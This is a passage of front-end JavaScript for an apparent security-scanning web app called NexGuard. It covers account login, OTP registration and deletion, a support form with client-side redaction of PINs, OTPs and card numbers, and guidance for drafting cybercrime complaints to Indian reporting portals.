      $('#accountPassword').value = ''; $('#accountConfirmPassword').value = '';
      $('#registrationVerifyFlow').hidden = false;
      $('#accountForm').hidden = true;
      $('#registrationOtp').value = result.dev_otp || '';
      setFormNotice('#registrationNotice', result.message);
      setFormError('#registrationError', '');
      $('#registrationOtp').focus();
    } else {
      const d = await apiRequest('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ identifier, password }) });
      const user = d.user || d;
      state.accountRevision++;
      state.user = { email: user.email || email, username: user.username || '', name: user.username || user.email || email };
      renderAccount();
      try { await loadServerHistory(); } catch { /* login remains successful if history refresh is unavailable */ }
      toast('You are logged in.');
      navigate('history');
    }
  } catch (err) {
    const message = friendlyError(err); setFormError('#accountError', message); if (!err.network) toast(message);
  } finally { button.disabled = false; button.innerHTML = `${state.accountMode === 'register' ? 'Create account' : 'Login'} <span>→</span>`; }
});

$('#registrationVerifyForm').addEventListener('submit', async event => {
  event.preventDefault();
  const otp = $('#registrationOtp').value.trim(), button = $('#registrationVerifyButton');
  setFormError('#registrationError', '');
  if (!/^\d{6}$/.test(otp)) { setFormError('#registrationError', 'Enter the 6-digit code.'); return; }
  button.disabled = true; button.textContent = 'Verifying…';
  try {
    const result = await apiRequest('/api/register/verify', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: state.pendingRegistrationEmail, otp }) });
    $('#registrationVerifyFlow').hidden = true;
    $('#registrationOtp').value = '';
    state.pendingRegistrationEmail = '';
    state.accountRevision++;
    state.user = { email: result.email, username: result.username, name: result.username || result.email };
    renderAccount();
    try { await loadServerHistory(); } catch { /* account creation remains successful */ }
    setFormNotice('#accountNotice', 'Thank you! Your account has been registered successfully.');
    toast('Thank you! Your account has been registered successfully.');
  } catch (err) { setFormError('#registrationError', friendlyError(err)); }
  finally { button.disabled = false; button.textContent = 'Verify and create account'; }
});

$('#registrationResendButton').addEventListener('click', async event => {
  const button = event.currentTarget;
  setFormError('#registrationError', ''); button.disabled = true; button.textContent = 'Sending…';
  try {
    const result = await apiRequest('/api/register/resend', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: state.pendingRegistrationEmail }) });
    if (result.code_sent !== true) throw new Error('The server did not confirm delivery of a new verification code.');
    $('#registrationOtp').value = result.dev_otp || '';
    setFormNotice('#registrationNotice', result.message || 'A new verification code was sent.');
  } catch (err) { setFormError('#registrationError', friendlyError(err)); }
  finally { button.disabled = false; button.textContent = 'Send a new code'; }
});

$('#registrationBackButton').addEventListener('click', () => {
  $('#registrationVerifyFlow').hidden = true;
  $('#accountForm').hidden = false;
  $('#registrationOtp').value = '';
  state.pendingRegistrationEmail = '';
  setFormError('#registrationError', '');
  $('#accountEmail').focus();
});

$('#requestDeleteAccountButton').addEventListener('click', async event => {
  const button = event.currentTarget;
  setFormError('#deleteAccountError', '');
  $('#deleteAccountForm').hidden = false;
  $('#deleteAccountOtp').disabled = true;
  $('#confirmDeleteAccountButton').disabled = true;
  setFormNotice('#deleteAccountNotice', 'Requesting a one-time code for the email address on your account…');
  button.disabled = true; button.textContent = 'Sending code…';
  try {
    const result = await apiRequest('/api/account/delete/request', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}' });
    $('#deleteAccountForm').hidden = false;
    $('#deleteAccountOtp').value = result.dev_otp || '';
    setFormNotice('#deleteAccountNotice', result.message || 'A code was sent to the email address on your account.');
    $('#deleteAccountOtp').disabled = false;
    $('#confirmDeleteAccountButton').disabled = false;
    $('#deleteAccountOtp').focus();
  } catch (err) {
    setFormNotice('#deleteAccountNotice', '');
    setFormError('#deleteAccountError', friendlyError(err));
    $('#deleteAccountForm').hidden = false;
    $('#deleteAccountOtp').disabled = true;
    $('#confirmDeleteAccountButton').disabled = true;
  }
  finally { button.disabled = false; button.textContent = 'Request deletion code'; }
});

$('#deleteAccountForm').addEventListener('submit', async event => {
  event.preventDefault();
  if (!window.confirm('Permanently delete your account and its account-linked data? This cannot be undone.')) return;
  const button = $('#confirmDeleteAccountButton'), otp = $('#deleteAccountOtp').value.trim();
  setFormError('#deleteAccountError', '');
  if (!/^\d{6}$/.test(otp)) { setFormError('#deleteAccountError', 'Enter the 6-digit code.'); return; }
  button.disabled = true; button.textContent = 'Deleting…';
  try {
    const result = await apiRequest('/api/account/delete/confirm', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ otp }) });
    state.accountRevision++; state.user = null; state.history.length = 0;
    $('#deleteAccountForm').reset(); $('#deleteAccountForm').hidden = true;
    renderAccount(); navigate('account'); toast(result.message || 'Your account was deleted.');
  } catch (err) { setFormError('#deleteAccountError', friendlyError(err)); }
  finally { button.disabled = false; button.textContent = 'Permanently delete account'; }
});

async function restoreAccount() {
  applyCapabilitiesUI();
  if (!capabilities.apiConfigured) {
    state.user = null;
    renderAccount();
    return;
  }
  const revision = state.accountRevision;
  try {
    const health = await apiRequest('/api/health');
    if (health?.capabilities && typeof health.capabilities === 'object') {
      Object.assign(capabilities, health.capabilities, { capabilitiesConfirmed: true });
      applyCapabilitiesUI();
    } else {
      Object.assign(capabilities, {
        capabilitiesConfirmed: false,
        fileScan: false,
        apkScan: false,
        qrImageUpload: false,
        maxUploadMb: 0,
      });
      applyCapabilitiesUI();
      const banner = $('#deploymentCapabilityBanner');
      if (banner) {
        banner.hidden = false;
        banner.innerHTML = '<span class="note-mark">!</span><p><strong>Outdated backend detected:</strong> The server at <code>' + escapeHTML(API_BASE) + '</code> responded without capability metadata, so the active upload limit cannot be confirmed. Restart NexGuard with <code>start_nexguard.bat</code>.</p>';
      }
    }
  } catch {
    Object.assign(capabilities, {
      capabilitiesConfirmed: false,
      fileScan: false,
      apkScan: false,
      qrImageUpload: false,
      maxUploadMb: 0,
    });
    applyCapabilitiesUI();
    const banner = $('#deploymentCapabilityBanner');
    if (banner) {
      const isCrossOriginLocal = location.protocol === 'file:' || location.origin !== API_BASE;
      banner.hidden = false;
      banner.innerHTML = isCrossOriginLocal
        ? '<span class="note-mark">!</span><p><strong>Frontend/backend origin mismatch:</strong> Browser security blocks requests from <code>' + escapeHTML(location.protocol === 'file:' ? 'file://' : location.origin) + '</code> to <code>' + escapeHTML(API_BASE) + '</code> unless <code>ALLOWED_ORIGIN</code> is set. Start <code>start_nexguard.bat</code> and open <code>http://127.0.0.1:8000</code>.</p>'
        : '<span class="note-mark">!</span><p><strong>Cannot reach NexGuard backend:</strong> Start the server with <code>start_nexguard.bat</code> (or <code>python main.py</code> in <code>NexGuard/Backend</code>) and reload <code>http://127.0.0.1:8000</code>.</p>';
    }
    state.user = null;
    renderAccount();
    return;
  }
  if (!capabilities.accounts) {
    state.user = null;
    renderAccount();
    return;
  }
  let d;
  try {
    d = await apiRequest('/api/me');
  } catch (err) {
    if (revision !== state.accountRevision) return;
    state.user = null; renderAccount(); if (!err.network) toast(friendlyError(err));
    return; // failed account restoration leaves guest scanning available
  }
  if (revision !== state.accountRevision) return;
  const user = d.user || (d.email ? d : null);
  state.user = user ? { email: user.email, username: user.username || '', name: user.username || user.email } : null;
  renderAccount();
  if (state.user) {
    try { await loadServerHistory(); } catch (err) { if (!err.network) toast(friendlyError(err)); }
  }
}
$('#logoutButton').addEventListener('click', async () => {
  const button = $('#logoutButton'); button.disabled = true;
  try {
    await apiRequest('/api/logout', { method: 'POST' });
    state.accountRevision++;
    state.user = null; state.history.length = 0; renderAccount();
    toast('You are logged out.'); navigate('account');
  } catch (err) { toast(friendlyError(err)); }
  finally { button.disabled = false; }
});

$('#clearHistoryButton').addEventListener('click', async () => {
  if (!state.user) { state.history.length = 0; renderHistory(); toast('Guest history cleared.'); return; }
  if (!window.confirm('Delete all scan history saved to your account?')) return;
  const button = $('#clearHistoryButton'); button.disabled = true;
  try {
    await apiRequest('/api/scans', { method: 'DELETE' });
    if ($('#historyDetailResult')) { $('#historyDetailResult').hidden = true; $('#historyDetailResult').replaceChildren(); }
    await loadServerHistory(); toast('Your saved scan history was cleared.');
  } catch (err) { toast(friendlyError(err)); }
  finally { button.disabled = false; }
});

$('#supportForm').addEventListener('submit', async event => {
  event.preventDefault();
  setFormNotice('#supportNotice', '');
  if (!capabilities.support) {
    setFormError('#supportError', 'Support message submission is disabled in static demo mode.');
    return;
  }
  const form = event.currentTarget;
  if (!form.reportValidity()) return;
  if (hasSensitiveSecret($('#supportName').value, $('#supportTopic').value, $('#supportMessage').value)) {
    showSecretRedactionError('#supportError', 'Do not include passwords, PINs, OTPs, CVVs, or card numbers in support messages.', () => {
      $('#supportMessage').value = redactSensitiveText($('#supportMessage').value);
    });
    return;
  }
  const button = $('#supportSubmitButton'); button.disabled = true; button.textContent = 'Sending…';
  setFormError('#supportError', '');
  const payload = Object.fromEntries(new FormData(form).entries());
  try {
    const res = await apiRequest('/api/support', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
    form.reset();
    const attached = res?.attached_scan
      ? ` Attached scan: ${res.attached_scan.scan_id} · ${res.attached_scan.target_type} · ${res.attached_scan.status} · Risk ${res.attached_scan.risk_level}.`
      : '';
    setFormNotice('#supportNotice', `${res?.message || 'Your support request was received.'}${attached}`);
    toast(res?.email_delivery === 'sent' ? 'Support request saved; email copy sent to NexGuard.' : 'Support request saved; email copy could not be sent.');
  } catch (err) { const message = friendlyError(err); setFormError('#supportError', message); if (!err.network) toast(message); }
  finally { button.disabled = false; button.innerHTML = 'Send support request <span>→</span>'; }
});

const COMPLAINT_STATUS_LABELS = {
  received: 'Received', under_review: 'Under review', needs_information: 'Needs information',
  draft_prepared: 'Draft prepared', closed: 'Closed'
};
const COMPLAINT_CATEGORY_GUIDANCE = {
  fake_website: {
    label: 'Fake or suspicious website / phishing link',
    hint: 'Include the full suspicious URL or domain and how it reached you (without opening or entering credentials).',
    identifierLabel: 'Suspected website URL or domain',
    identifierPlaceholder: 'e.g. https://example-verify-login.invalid/path',
    descriptionPlaceholder: 'Describe where you received the link, what the site claimed, and what it asked for. Never enter passwords, PINs, OTPs, CVVs, or full card numbers.',
    lossLabel: 'Money or payment requested / lost (optional)',
    lossPlaceholder: 'Amount and currency if any, e.g. INR 2,500',
    evidencePlaceholder: 'List locally saved webpage screenshots, SMS/email headers, or NexGuard scan IDs. Do not upload files or card/OTP details.',
    checklist: [
      'Exact suspicious URL, SMS/email text containing the link, and timestamp (without clicking or entering credentials).',
      'Screenshots of the webpage, sender address, or fake login prompt saved locally on your device.',
      'NexGuard scan ID and engine findings if you scanned the link or QR code.',
      'Bank or card block confirmation reference if you interacted with the page (never passwords, PINs, or OTPs).'
    ],
    channels: [
      { name: 'National Cybercrime Reporting Portal (India)', url: 'https://cybercrime.gov.in/', note: "Select 'Report Cyber Crime' -> Financial/Phishing; verify OTP/identity directly on cybercrime.gov.in." },
      { name: 'National Cyber Helpline 1930 / Bank Fraud Desk', url: '', note: 'If money left an account or card, call your bank and helpline 1930 promptly; outside India use your national CERT or local police portal.' }
    ]
  },
  fake_app: {
    label: 'Fake or harmful app / APK',
    hint: 'Note the app name, package ID, download source, and any SHA-256 hash from NexGuard. Keep APK files on your device.',
    identifierLabel: 'Suspected app name, package name, or download link',
    identifierPlaceholder: 'e.g. SupportHelper.apk (com.fake.support) or app store link',
    descriptionPlaceholder: 'Describe who sent the app, how it was installed or offered, and what permissions or actions it requested. Never enter PINs, passwords, or OTPs.',
    lossLabel: 'Money or payment requested / lost (optional)',
    lossPlaceholder: 'Amount and currency if any, e.g. INR 5,000',
    evidencePlaceholder: 'List locally saved screenshots, package name, APK SHA-256 hash, or uninstall steps taken.',
    checklist: [
      'Where and how the app or .apk file was shared (chat link, fake store page, SMS, or ad).',
      'App name, Android package name, SHA-256 hash, or certificate fingerprint if scanned with NexGuard.',
      'Screenshots of permission prompts, fake branding, or messages urging installation.',
      'Record of uninstall or device isolation steps taken (keep files on your device until requested by the official authority).'
    ],
    channels: [
      { name: 'National Cybercrime Reporting Portal (India)', url: 'https://cybercrime.gov.in/', note: 'Attach saved screenshots and the APK hash directly on the official portal.' },
      { name: 'App Store Abuse Report & Helpline 1930', url: '', note: 'If payment or banking access was compromised, notify your bank immediately and report via 1930 or your local cyber authority.' }
    ]
  },
  call_or_message: {
    label: 'Fraudulent call, SMS, messaging account, or social profile',
    hint: 'Provide the caller number, SMS sender ID, messaging @handle, or social profile link and approximate date/time.',
    identifierLabel: 'Caller number, SMS sender ID, messaging handle, or profile link',
    identifierPlaceholder: 'e.g. +91-98XXXXXXXX, VM-SAMPLE, @support_desk, or profile URL',
    descriptionPlaceholder: 'Describe what the caller/sender claimed (e.g., KYC block, prize, remote access app) and approximate time. Never enter passwords, PINs, OTPs, or card numbers.',
    lossLabel: 'Money or payment requested / lost (optional)',
    lossPlaceholder: 'Amount demanded or lost, e.g. INR 1,500',
    evidencePlaceholder: 'List call-log timestamps, SMS sender details, or chat screenshots kept locally on your device.',
    checklist: [
      'Caller phone number(s), SMS sender ID/text, messaging handle, or social profile link.',
      'Exact date, time, and summary of requests made (e.g., KYC update, remote-access app, or urgent transfer).',
      'Call-log and chat screenshots saved locally (crop or redact unrelated personal details).',
      'Any fake links or QR codes sent inside the message.'
    ],
    channels: [
      { name: 'National Cybercrime Reporting Portal (India)', url: 'https://cybercrime.gov.in/', note: 'Report under Suspect / Unsolicited Communication or Social Media Fraud after logging in directly on the portal.' },
      { name: 'Chakshu / Sanchar Saathi (Suspected Fraud Comms) & Platform Report', url: 'https://sancharsaathi.gov.in/', note: 'Report suspected fraud calls/SMS to telecom portals (such as Chakshu in India) or in-app abuse reporting; call 1930 if funds were lost.' }
    ]
  },
  payment_fraud: {
    label: 'Payment request or transaction fraud (UPI, card, bank)',
    hint: 'Include the recipient UPI ID, merchant name, or masked reference — NEVER enter PINs, OTPs, CVVs, or full card numbers.',
    identifierLabel: 'Recipient UPI ID, merchant name, phone, or masked account',
    identifierPlaceholder: 'e.g. scammer@upi, merchant name, or masked ref XXXX1234',
    descriptionPlaceholder: 'Describe the payment request, QR code, or unauthorized debit timeline and bank dispute status. Never enter ATM/UPI PINs, OTPs, CVVs, or full card numbers.',
    lossLabel: 'Amount requested or debited (with currency)',
    lossPlaceholder: 'e.g. INR 12,000 via UPI / card',
    evidencePlaceholder: 'List UTR / transaction reference IDs, bank dispute ticket numbers, and local receipt screenshots (no PIN/OTP/CVV/full card numbers).',
    checklist: [
      'Transaction reference / UTR number, exact amount, currency, date, and time from your bank statement.',
      'Recipient UPI ID, merchant name, phone number, or masked destination reference (never include your PIN, OTP, CVV, or full card number).',
      'Screenshots of the payment request, QR code, invoice, or conversation leading to the transfer.',
      'Complaint or dispute ticket number issued by your bank, card issuer, or payment app.'
    ],
    channels: [
      { name: 'National Cyber Helpline 1930 & Cybercrime Portal', url: 'https://cybercrime.gov.in/', note: 'Report financial fraud at cybercrime.gov.in or call 1930 promptly; notify your bank/payment provider dispute desk immediately.' },
      { name: 'Bank / Payment App Grievance & Card Chargeback Desk', url: '', note: "File an unauthorized or scam transaction dispute using your bank's official app or branch channel." }
    ]
  },
  impersonation: {
    label: 'Brand, bank, government, or person impersonation',
    hint: 'Identify both the impersonated organization/person and the fake handle, domain, number, or profile used.',
    identifierLabel: 'Impersonated entity and fake domain, number, or handle',
    identifierPlaceholder: 'e.g. Fake Bank Support — @fake_bank_help / https://bank-help.invalid',
    descriptionPlaceholder: 'Describe who was impersonated, how they contacted you, and what documents, links, or payments they requested. Never share passwords, PINs, or OTPs.',
    lossLabel: 'Money or payment requested / lost (optional)',
    lossPlaceholder: 'Amount and currency if any, e.g. INR 4,000',
    evidencePlaceholder: 'List locally saved screenshots of forged notices, fake IDs, spoofed emails, or cloned profiles.',
    checklist: [
      'Impersonated organization/person name alongside the fake handle, domain, phone number, or profile URL.',
      'Screenshots of fake ID cards, forged notices, spoofed emails, or cloned social profiles.',
      'NexGuard URL or QR scan findings if a lookalike domain or QR payload was checked.',
      'Timeline of contact and any payment or data requests made by the impersonator.'
    ],
    channels: [
      { name: 'National Cybercrime Reporting Portal (India)', url: 'https://cybercrime.gov.in/', note: 'Submit identity theft or impersonation details directly on the official portal with your saved screenshots.' },
      { name: 'Affected Brand / Bank Official Support & Helpline 1930', url: '', note: 'Alert the impersonated institution through its verified website/number so they can warn customers or issue takedowns.' }
    ]
  },
  other: {
    label: 'Other suspected cyber incident',
    hint: 'Share only factual details needed to prepare your draft. Keep files and screenshots on your own device.',
    identifierLabel: 'Suspected website, app, phone, messaging handle, social profile, or payment ID',
    identifierPlaceholder: 'Paste URL, app name, caller number, @handle, profile link, or payment handle',
    descriptionPlaceholder: 'Describe the sequence of events and requests made. Never enter passwords, PINs, OTPs, CVVs, or full card numbers.',
    lossLabel: 'Money or payment requested / lost (optional)',
    lossPlaceholder: 'Amount and currency, e.g. INR 2,500',
    evidencePlaceholder: 'List UTR/reference IDs or screenshots kept on your device. Do not upload files or card/OTP details here.',
    checklist: [
      'Chronological timeline with dates, times, accounts, and identifiers involved.',
      'Screenshots, message exports, or NexGuard scan IDs/SHA-256 hashes saved locally.',
      'Any financial reference numbers without entering passwords, PINs, OTPs, CVVs, or full card numbers.'
    ],
    channels: [
      { name: 'National Cybercrime Reporting Portal (India)', url: 'https://cybercrime.gov.in/', note: 'Review and submit directly via your national cybercrime portal or local law enforcement.' }
    ]
  }
};
function updateComplaintCategoryPrompts() {
  const cat = $('#complaintCategory')?.value;
  const g = COMPLAINT_CATEGORY_GUIDANCE[cat] || COMPLAINT_CATEGORY_GUIDANCE.other;
  const hint = $('#complaintCategoryHint');
  if (hint) { hint.textContent = cat ? g.hint : ''; hint.hidden = !cat; }
  if ($('#complaintIdentifierLabel')) $('#complaintIdentifierLabel').textContent = g.identifierLabel;
  if ($('#complaintIdentifier')) $('#complaintIdentifier').placeholder = g.identifierPlaceholder;
  if ($('#complaintDescription')) $('#complaintDescription').placeholder = g.descriptionPlaceholder;
  if ($('#complaintLossLabel')) $('#complaintLossLabel').textContent = g.lossLabel;
  if ($('#complaintLoss')) $('#complaintLoss').placeholder = g.lossPlaceholder;
  if ($('#complaintEvidence')) $('#complaintEvidence').placeholder = g.evidencePlaceholder;
}
async function prepareComplaintFromScan(kind, d) {
  const target = d?.qr_info?.safe_display || d?.target_name || '';
  const targetType = String(d?.target_type || kind || '').toUpperCase();
  const inferredCategory = targetType === 'APK' || /\.apk$/i.test(target)
    ? 'fake_app'
    : (targetType === 'URL' || (targetType === 'QR' && d?.qr_info?.content_type === 'url'))
      ? 'fake_website'
      : 'other';
  await navigate('support');
  if ($('#complaintCategory')) $('#complaintCategory').value = inferredCategory;
  updateComplaintCategoryPrompts();
  if ($('#complaintIdentifier') && target) $('#complaintIdentifier').value = target.slice(0, 500);
  const scanSelect = $('#complaintLinkedScan');
  if (scanSelect && d?.scan_id && Array.from(scanSelect.options).some(opt => opt.value === d.scan_id)) {
    scanSelect.value = d.scan_id;
  }
  if ($('#complaintReviewPanel')) $('#complaintReviewPanel').hidden = true;
  pendingComplaintPayload = null;
  $('#complaintHeading')?.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'start' });
  toast('Prefilled incident details from scan. Review and complete your statements below.');
}
const NUMERIC_SECRET_RE = /\b(?:otp|one[- ]time[- ]?(?:password|passcode|pin)|(?:atm|upi|card|debit|credit|bank|login)[- ]?pin|mpin)\b\s*(?:is|was|=|:|-|#)?\s*\d{4,10}\b|\b(?:cvv2?|cvc2?)\b\s*(?:is|was|=|:|-|#)?\s*\d{3,4}\b/i;
const ASSIGNED_SECRET_RE = /\b(pin|passcode|password)\b(\s*(?:is|was|=|:)\s*)(\S{4,64})/gi;
const SAFE_SECRET_PROSE_WORDS = new Set([
  'stolen', 'leaked', 'compromised', 'hacked', 'changed', 'reset', 'blocked',
  'locked', 'expired', 'required', 'requested', 'asked', 'needed', 'entered',
  'shared', 'exposed', 'unknown', 'forgotten', 'invalid', 'wrong', 'correct',
  'sent', 'received', 'used', 'missing', 'disabled', 'updated', 'verified',
  'rejected', 'taken', 'copied', 'captured', 'phished', 'similar', 'different',
  'weak', 'strong', 'saved', 'stored', 'visible', 'shown', 'redacted'
]);
const POSTAL_PIN_PREFIX_RE = /\b(?:postal|branch|zip|area)\s+$/i;
const PAN_CANDIDATE_RE = /\b(?:\d[ -]?){12,18}\d\b/g;
function isSafeSecretMatch(text, offset, keyword, connector, value) {
  const cleaned = value.replace(/^[.,;:!?"'()[\]{}]+|[.,;:!?"'()[\]{}]+$/g, '');
  if (!cleaned || /^(?:REDACTED|REDACTED_CARD)$/i.test(cleaned) || /^[*xX#_-]{4,}$/.test(cleaned)) return true;
  if (keyword.toLowerCase() === 'pin' && POSTAL_PIN_PREFIX_RE.test(text.slice(0, offset))) return true;
  const conn = connector.trim().toLowerCase();
  if ((conn === 'is' || conn === 'was') && SAFE_SECRET_PROSE_WORDS.has(cleaned.toLowerCase())) return true;
  return false;
}
function luhnValid(digits) {
  let sum = 0;
  for (let i = 0; i < digits.length; i++) {
    let d = digits.charCodeAt(digits.length - 1 - i) - 48;
    if (i % 2 === 1) { d *= 2; if (d > 9) d -= 9; }
    sum += d;
  }
  return sum % 10 === 0;
}
function hasSensitiveSecret(...fields) {
  return fields.some(val => {
    if (typeof val !== 'string' || !val) return false;
    if (NUMERIC_SECRET_RE.test(val)) return true;
    ASSIGNED_SECRET_RE.lastIndex = 0;
    let m;
    while ((m = ASSIGNED_SECRET_RE.exec(val)) !== null) {
      if (!isSafeSecretMatch(val, m.index, m[1], m[2], m[3])) return true;
    }
    PAN_CANDIDATE_RE.lastIndex = 0;
    while ((m = PAN_CANDIDATE_RE.exec(val)) !== null) {
      const digits = m[0].replace(/\D/g, '');
      if (digits.length >= 13 && digits.length <= 19 && luhnValid(digits)) return true;
    }
    return false;
  });
}
function redactSensitiveText(text) {
  if (typeof text !== 'string' || !text) return text;
  let out = text
    .replace(/\b((?:otp|one[- ]time[- ]?(?:password|passcode|pin)|(?:atm|upi|card|debit|credit|bank|login)[- ]?pin|mpin)\b\s*(?:is|was|=|:|-|#)?\s*)\d{4,10}\b/gi, '$1[REDACTED]')
    .replace(/\b((?:cvv2?|cvc2?)\b\s*(?:is|was|=|:|-|#)?\s*)\d{3,4}\b/gi, '$1[REDACTED]')
    .replace(ASSIGNED_SECRET_RE, (match, kw, sep, val, offset, full) => (
      isSafeSecretMatch(full, offset, kw, sep, val) ? match : `${kw}${sep}[REDACTED]`
    ));
  out = out.replace(PAN_CANDIDATE_RE, match => {
    const digits = match.replace(/\D/g, '');
    return (digits.length >= 13 && digits.length <= 19 && luhnValid(digits)) ? '[REDACTED CARD]' : match;
  });
  return out;
}
function showSecretRedactionError(id, message, onRedact) {
  setFormError(id, message);
  const el = $(id);
  if (!el || !onRedact) return;
  const btn = document.createElement('button');
  btn.type = 'button';
  btn.className = 'btn btn-secondary btn-small';
  btn.style.marginLeft = '8px';
  btn.textContent = 'Redact detected secrets';
  btn.addEventListener('click', () => {
    onRedact();
    setFormError(id, '');
    toast('Sensitive values replaced with [REDACTED]. Review the text before continuing.');
  });
  el.appendChild(btn);
}
function populateComplaintScanOptions() {
  const sel = $('#complaintLinkedScan');
  const hint = $('#complaintLinkedScanHint');
  if (!sel) return;
  const prev = sel.value;
  sel.replaceChildren();
  const base = document.createElement('option');
  base.value = '';
  base.textContent = 'None (user claims only — no NexGuard scan linked)';
  sel.appendChild(base);
  const owned = state.user ? state.history.filter(item => item.scanId) : [];
  owned.forEach(item => {
    const opt = document.createElement('option');
    opt.value = item.scanId;
    opt.textContent = `${item.scanId} · ${item.type} · ${item.name} (${item.status})`;
    sel.appendChild(opt);
  });
  if (owned.some(item => item.scanId === prev)) sel.value = prev;
  sel.disabled = !state.user || !owned.length;
  if (hint) {
    hint.textContent = state.user
      ? (owned.length ? 'Selecting a scan adds verified NexGuard findings in Section 2 separately from your claims.' : 'No saved scans on your account yet. Run a scan first or submit user claims only.')
      : 'Sign in with saved scan history to link verified NexGuard findings, or continue as a guest with user claims only.';
  }
}
function populateSupportScanOptions() {
  const sel = $('#supportLinkedScan');
  const hint = $('#supportLinkedScanHint');
  if (!sel) return;
  const prev = sel.value;
  sel.replaceChildren();
  const none = document.createElement('option');
  none.value = ''; none.textContent = 'No scan attached'; sel.appendChild(none);
  const owned = state.user ? state.history.filter(item => item.scanId) : [];
  owned.forEach(item => {
    const option = document.createElement('option');
    option.value = item.scanId;
    option.textContent = `${item.scanId} · ${item.targetType || item.type} · ${item.rawStatus || item.status} · ${item.riskLevel || 'UNDETERMINED'}`;
    sel.appendChild(option);
  });
  if (owned.some(item => item.scanId === prev)) sel.value = prev;
  sel.disabled = !state.user || !owned.length;
  if (hint) hint.textContent = state.user
    ? (owned.length ? 'The selected scan ID, target type, recorded verdict, and risk level will be included with your message.' : 'No saved scans yet. Your support message can still be sent without an attachment.')
    : 'Sign in with saved scan history to attach a scan; you can still send this message without one.';
}
$('#supportLinkedScan')?.addEventListener('change', event => {
  const selected = state.history.find(item => item.scanId === event.currentTarget.value);
  const hint = $('#supportLinkedScanHint');
  if (hint && selected) {
    hint.textContent = `Attached: ${selected.scanId} · ${selected.targetType || selected.type} · ${selected.rawStatus || selected.status} · Risk ${selected.riskLevel || 'UNDETERMINED'}. This is a stored NexGuard result, not verification of your support claim.`;
  } else if (hint) {
    populateSupportScanOptions();
  }
});
function downloadTextFile(filename, content) {
  const blob = new Blob([content], { type: 'text/plain;charset=utf-8' });
  const url = URL.createObjectURL(blob);
  const link = document.createElement('a');
  link.href = url;
  link.download = filename;
  document.body.appendChild(link);
  link.click();
  link.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}
function buildLocalComplaintPreview(payload) {
  const guidance = COMPLAINT_CATEGORY_GUIDANCE[payload.category] || COMPLAINT_CATEGORY_GUIDANCE.other;
  const linked = payload.scan_id ? state.history.find(h => h.scanId === payload.scan_id) : null;
  const scanFacts = linked ? {
    scan_id: linked.scanId,
    target_type: linked.targetType || linked.type,
    target_name: linked.name,
    sha256: linked.sha256 || '',
    status: linked.rawStatus || linked.status,
    risk_level: linked.riskLevel,
    scanned_at: linked.scannedAt || linked.time || '',
    partial_result: Boolean(linked.partialResult),
    coverage_summary: linked.coverage ? `${linked.coverage.completed || 0}/${linked.coverage.total || 0} checks completed` : 'Recorded scan',
    findings: (linked.indicators || []).slice(0, 6).map(f => ({ severity: f.severity || 'info', title: f.title || 'Signal noted' }))
  } : null;
  const lines = [
    'CYBER INCIDENT REPORT — USER-EDITABLE DRAFT',
    'Prepared for your review before independent submission. NexGuard does NOT submit complaints, verify user claims, or promise specific outcomes.',
    '',
    '================================================================',
    'SECTION 1: USER-PROVIDED CLAIMS (Not independently verified by NexGuard)',
    '================================================================',
    `Incident category: ${guidance.label}`,
    `Incident date: ${payload.incident_date || 'Not provided'}`,
    `Suspected website / app / phone / account / payment identifier: ${payload.suspect_identifier}`,
    `Reported financial loss (if any): ${payload.loss_amount || 'Not provided'}`,
    '',
    'Incident narrative (as stated by complainant):',
    payload.description
  ];
  if (payload.evidence_notes) {
    lines.push('', 'Evidence notes listed by complainant (saved locally, not uploaded to NexGuard):', payload.evidence_notes);
  }
  lines.push(
    '',
    '================================================================',
    'SECTION 2: TECHNICAL FACTS CHECKED BY NEXGUARD (Static / Local Lookup Record)',
    '================================================================'
  );
  if (scanFacts) {
    lines.push(
      `Linked Scan ID: ${scanFacts.scan_id} (${scanFacts.target_type})`,
      `Checked target: ${scanFacts.target_name}`,
      `Checked at (UTC): ${scanFacts.scanned_at}`
    );
    if (scanFacts.sha256) lines.push(`File SHA-256: ${scanFacts.sha256}`);
    lines.push(`Recorded NexGuard status: ${scanFacts.status} (Risk level: ${scanFacts.risk_level}; ${scanFacts.coverage_summary})`);
    if (scanFacts.partial_result) lines.push("Partial scan notice: Not all configured checks completed; 'no detection' does not prove safety.");
    if (scanFacts.findings.length) {
      lines.push('Observed static/reputation signals:');
      scanFacts.findings.forEach(item => lines.push(`  - [${String(item.severity || 'info').toUpperCase()}] ${item.title}`));
    } else {
      lines.push("Observed static/reputation signals: None recorded in completed checks (note: 'no detection' does not prove safety).");
    }
  } else {
    lines.push(
      'No NexGuard scan record was linked to this draft.',
      'NexGuard has NOT independently checked the suspected URL, app, caller, account, or transaction details listed in Section 1.'
    );
  }
  lines.push(
    '',
    '================================================================',
    'SECTION 3: EVIDENCE CHECKLIST & SELF-SUBMISSION REMINDERS',
    '================================================================',
    'Prepare these items on your own device before opening the official portal:',
    ...guidance.checklist.map(item => `  [ ] ${item}`),
    '',
    'Official reporting handoff (user-initiated):',
    ...guidance.channels.map(ch => `  - ${ch.name}${ch.url ? ` (${ch.url})` : ''}: ${ch.note}`),
    '  - Outside India: submit directly via your local police cyber unit or national CERT reporting channel.',
    '  - Review and edit every line above, complete login, identity verification, and any official portal OTP entry directly on the government site, attach your local evidence files there, and keep your portal acknowledgment ID.',
    '  - Reminder: Never enter passwords, card/UPI PINs, OTPs, CVVs, or full card numbers into NexGuard.'
  );
  return { guidance, scanFacts, draft: lines.join('\n') };
}
function renderFactsComparisonHTML(categoryLabel, userClaims, scanFacts) {
  return `<div class="complaint-facts-split">
    <div class="complaint-fact-card">
      <span class="complaint-fact-badge">User-provided claims · Unverified</span>
      <h4>${escapeHTML(categoryLabel || 'Reported incident')}</h4>
      <p><strong>Identifier:</strong> ${escapeHTML(userClaims.suspect_identifier || '')}</p>
      <p><strong>Date:</strong> ${escapeHTML(userClaims.incident_date || 'Not provided')} · <strong>Amount:</strong> ${escapeHTML(userClaims.loss_amount || 'Not provided')}</p>
      <p class="complaint-fact-description">${escapeHTML(userClaims.description || '')}</p>
